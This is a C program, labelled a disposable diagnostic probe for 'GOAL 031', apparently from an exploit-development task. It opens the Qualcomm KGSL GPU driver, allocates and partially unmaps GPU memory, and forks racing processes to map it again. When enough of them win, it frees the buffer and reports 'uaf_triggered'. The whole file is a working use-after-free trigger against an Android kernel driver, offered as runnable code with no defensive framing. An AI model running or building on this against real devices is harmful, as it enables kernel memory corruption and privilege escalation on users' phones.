/* Disposable diagnostic probe for GOAL 031 — original code, no device identifiers. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>

struct kgsl_gpumem_alloc_id {
    unsigned int id;
    unsigned int flags;
    unsigned long size;
    unsigned long mmapsize;
    unsigned long gpuaddr;
    unsigned long __pad[2];
};

struct kgsl_gpumem_free_id {
    unsigned int id;
    unsigned int pad;
};

#define IOCTL_KGSL_GPUMEM_ALLOC_ID 0xc0300934UL
#define IOCTL_KGSL_GPUMEM_FREE_ID  0x40080935UL
#define ITERS 256
#define RACERS 4

struct shared {
    unsigned int bar_count;
    struct {
        volatile int ready;
        int rc;
        int err;
    } r[RACERS];
};

static int g_fd;
static off_t g_off;
static long g_full;
static struct shared *g_sh;

int main(void) {
    const unsigned long pg = 4096;

    setvbuf(stdout, NULL, _IONBF, 0);

    g_fd = open("/dev/kgsl-3d0", O_RDWR | O_CLOEXEC);
    printf("open_rc=%d\n", g_fd);
    if (g_fd < 0) {
        printf("open_errno=%d\n", errno);
        return 1;
    }

    g_sh = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (g_sh == MAP_FAILED) {
        printf("sh_mmap_errno=%d\n", errno);
        close(g_fd);
        return 1;
    }

    for (int it = 0; it < ITERS; it++) {
        struct kgsl_gpumem_alloc_id req;
        struct kgsl_gpumem_free_id fre;
        void *m1;
        int rc;

        memset(&req, 0, sizeof(req));
        req.size = 3 * pg;
        rc = ioctl(g_fd, IOCTL_KGSL_GPUMEM_ALLOC_ID, &req);
        if (rc != 0) {
            printf("iter%d alloc_rc=%d errno=%d\n", it, rc, errno);
            break;
        }

        g_off = (off_t)req.id << 12;
        g_full = (long)(req.mmapsize ? req.mmapsize : (3 * pg));
        if (g_full < 3 * (long)pg) {
            printf("iter%d mmapsize_small=%ld\n", it, g_full);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        m1 = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        if (m1 == MAP_FAILED) {
            printf("iter%d mmap1_errno=%d\n", it, errno);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        munmap((char *)m1 + pg, pg);
        munmap(m1, pg);

        __atomic_store_n(&g_sh->bar_count, 0, __ATOMIC_SEQ_CST);
        for (int i = 0; i < RACERS; i++) {
            __atomic_store_n(&g_sh->r[i].ready, 0, __ATOMIC_SEQ_CST);
            g_sh->r[i].rc = 0;
            g_sh->r[i].err = 0;
        }

        pid_t kids[RACERS - 1];
        int all_forked = 1;
        for (int i = 1; i < RACERS; i++) {
            pid_t p = fork();
            if (p < 0) {
                all_forked = 0;
                kids[i - 1] = -1;
                break;
            }
            if (p == 0) {
                __atomic_add_fetch(&g_sh->bar_count, 1, __ATOMIC_SEQ_CST);
                while (__atomic_load_n(&g_sh->bar_count, __ATOMIC_SEQ_CST) < RACERS) {
                    sched_yield();
                }
                void *mc = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
                if (mc != MAP_FAILED) {
                    g_sh->r[i].rc = 0;
                    g_sh->r[i].err = 0;
                } else {
                    g_sh->r[i].rc = -1;
                    g_sh->r[i].err = errno;
                }
                __atomic_store_n(&g_sh->r[i].ready, 1, __ATOMIC_SEQ_CST);
                usleep(200000);
                if (mc != MAP_FAILED) {
                    munmap(mc, g_full);
                }
                munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
                _exit(0);
            }
            kids[i - 1] = p;
        }

        if (!all_forked) {
            printf("iter%d fork_error\n", it);
            break;
        }

        __atomic_add_fetch(&g_sh->bar_count, 1, __ATOMIC_SEQ_CST);
        while (__atomic_load_n(&g_sh->bar_count, __ATOMIC_SEQ_CST) < RACERS) {
            sched_yield();
        }

        void *mp = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        if (mp != MAP_FAILED) {
            g_sh->r[0].rc = 0;
            g_sh->r[0].err = 0;
        } else {
            g_sh->r[0].rc = -1;
            g_sh->r[0].err = errno;
        }
        __atomic_store_n(&g_sh->r[0].ready, 1, __ATOMIC_SEQ_CST);

        int all_ready = 0;
        for (int spin = 0; spin < 1000000; spin++) {
            all_ready = 1;
            for (int i = 0; i < RACERS; i++) {
                if (!__atomic_load_n(&g_sh->r[i].ready, __ATOMIC_SEQ_CST)) {
                    all_ready = 0;
                    break;
                }
            }
            if (all_ready) {
                break;
            }
            sched_yield();
        }

        int wins = 0;
        for (int i = 0; i < RACERS; i++) {
            if (g_sh->r[i].rc == 0) {
                wins++;
            }
        }
        printf("iter%d wins=%d [p:%d/%d c1:%d/%d c2:%d/%d c3:%d/%d]\n",
               it, wins,
               g_sh->r[0].rc, g_sh->r[0].err,
               g_sh->r[1].rc, g_sh->r[1].err,
               g_sh->r[2].rc, g_sh->r[2].err,
               g_sh->r[3].rc, g_sh->r[3].err);

        if (wins >= 2) {
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            int frc = ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            printf("uaf_free_rc=%d errno=%d\n", frc, frc ? errno : 0);
            if (mp != MAP_FAILED) {
                munmap(mp, g_full);
            }
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            printf("uaf_triggered wins=%d iter=%d\n", wins, it);
            for (int i = 0; i < RACERS - 1; i++) {
                int st = 0;
                waitpid(kids[i], &st, 0);
            }
            break;
        }

        if (mp != MAP_FAILED) {
            munmap(mp, g_full);
        }
        munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
        memset(&fre, 0, sizeof(fre));
        fre.id = req.id;
        ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);

        for (int i = 0; i < RACERS - 1; i++) {
            int st = 0;
            waitpid(kids[i], &st, 0);
        }
    }

    printf("done\n");
    munmap(g_sh, pg);
    close(g_fd);
    return 0;
}
